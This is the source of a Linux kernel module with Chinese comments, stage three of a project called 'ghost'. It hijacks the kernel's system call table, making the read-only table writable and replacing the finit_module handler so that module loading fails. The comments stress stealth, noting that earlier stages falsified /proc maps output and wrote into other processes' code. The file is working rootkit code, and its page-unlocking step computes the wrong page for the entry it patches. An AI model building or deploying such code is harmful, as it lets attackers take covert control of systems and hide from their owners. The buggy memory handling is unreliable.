// ghost/kernel/ghost_p3.c —— P3 阶段1：内核 syscall 代理
//
// P1/P2 的能力：
//   P1  内核改 /proc/<pid>/maps 的输出（kretprobe seq_read）
//   P2  在目标进程里 mmap + 写入 + 读回 + 写穿只读代码段
//
// 本步验证的是「内核直接改 syscall 行为」——目标进程一个字节都不动。
// 这是隐蔽性最高的一层：
//   - maps 里零新段
//   - 代码段 CRC 不变
//   - ArtMethod 不碰
//   - 不用 ptrace、不建线程、不开 fd
//
// ★ 为什么先拿 finit_module 做验证：
//   这个 syscall 只有 insmod 会调。hook 它、让它返回 -EPERM，就能用
//   「再 insmod 一个模块应该失败」来验证 hook 生效，而且绝不波及系统其它部分。
//   如果 hook 的是 read/openat，一次写错就会让整机卡死。
//
// 步骤：
//   1) kallsyms 拿 sys_call_table 地址
//   2) set_memory_rw 解开只读（sys_call_table 在 rodata 里）
//   3) 备份 sys_call_table[__NR_finit_module]，换成我们的 handler
//   4) set_memory_ro 恢复只读
//   5) 卸载时换回去
//
// 用法：insmod ghost_p3.ko
// 验证：再 insmod 任何模块 -> 应返回 -EPERM，dmesg 里能看到拦截记录
// 恢复：rmmod ghost_p3

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <linux/version.h>
#include <asm/set_memory.h>
#include <asm/unistd.h>

#define GHOST_TAG "ghost_p3"

typedef long (*syscall_fn_t)(const struct pt_regs *regs);

static unsigned long *p_sys_call_table;
static syscall_fn_t orig_finit_module;
static int hooked;

static void *ghost_lookup(const char *name)
{
	struct kprobe kp = {
		.symbol_name = name,
	};
	unsigned long addr = 0;

	if (register_kprobe(&kp) == 0) {
		addr = (unsigned long)kp.addr;
		unregister_kprobe(&kp);
	}
	return (void *)addr;
}

/* 我们的 handler：只拦 finit_module，其它什么都不做 */
static long ghost_finit_module(const struct pt_regs *regs)
{
	pr_info(GHOST_TAG ": finit_module 被拦截  comm=%s pid=%d\n",
		current->comm, current->pid);
	return -EPERM;
}

static int __init ghost_p3_init(void)
{
	unsigned long table_addr;
	unsigned long page;
	int npages;
	int err;

	pr_info(GHOST_TAG ": ==== loaded ====\n");

	p_sys_call_table = (unsigned long *)ghost_lookup("sys_call_table");
	if (!p_sys_call_table) {
		pr_err(GHOST_TAG ": 找不到 sys_call_table\n");
		return 0;
	}
	table_addr = (unsigned long)p_sys_call_table;
	pr_info(GHOST_TAG ": sys_call_table @ %px\n", (void *)table_addr);

	/* finit_module 条目所在页。保守起见，覆盖它后面一页也一起放开 */
	page = table_addr & PAGE_MASK;
	npages = 1;
	if ((table_addr & ~PAGE_MASK) + sizeof(unsigned long) > PAGE_SIZE)
		npages = 2;

	err = set_memory_rw(page, npages);
	if (err) {
		pr_err(GHOST_TAG ": set_memory_rw 失败: %d\n", err);
		return 0;
	}
	pr_info(GHOST_TAG ": 已临时解除只读（%d 页）\n", npages);

	orig_finit_module = (syscall_fn_t)p_sys_call_table[__NR_finit_module];
	p_sys_call_table[__NR_finit_module] = (unsigned long)ghost_finit_module;
	hooked = 1;

	pr_info(GHOST_TAG ": 原 finit_module handler = %px -> 换成 %px\n",
		(void *)orig_finit_module, (void *)ghost_finit_module);

	err = set_memory_ro(page, npages);
	if (err)
		pr_warn(GHOST_TAG ": set_memory_ro 恢复失败: %d\n", err);
	else
		pr_info(GHOST_TAG ": 已恢复只读\n");

	pr_info(GHOST_TAG ": 现在再 insmod 任何模块都会被拒绝（-EPERM）\n");
	pr_info(GHOST_TAG ": rmmod ghost_p3 可恢复\n");
	return 0;
}

static void __exit ghost_p3_exit(void)
{
	unsigned long table_addr = (unsigned long)p_sys_call_table;
	unsigned long page;
	int npages, err;

	pr_info(GHOST_TAG ": bye, 正在恢复 syscall 表\n");

	if (hooked && p_sys_call_table && orig_finit_module) {
		page = table_addr & PAGE_MASK;
		npages = 1;
		if ((table_addr & ~PAGE_MASK) + sizeof(unsigned long) > PAGE_SIZE)
			npages = 2;

		err = set_memory_rw(page, npages);
		if (!err) {
			p_sys_call_table[__NR_finit_module] =
				(unsigned long)orig_finit_module;
			set_memory_ro(page, npages);
			pr_info(GHOST_TAG ": finit_module 已还原\n");
		} else {
			pr_err(GHOST_TAG ": 无法解除只读，syscall 表未还原！\n");
		}
		hooked = 0;
	}
	pr_info(GHOST_TAG ": done\n");
}

module_init(ghost_p3_init);
module_exit(ghost_p3_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("ghost P3-1: kernel syscall proxy via sys_call_table");
MODULE_AUTHOR("ghost");
MODULE_VERSION("0.1.0");
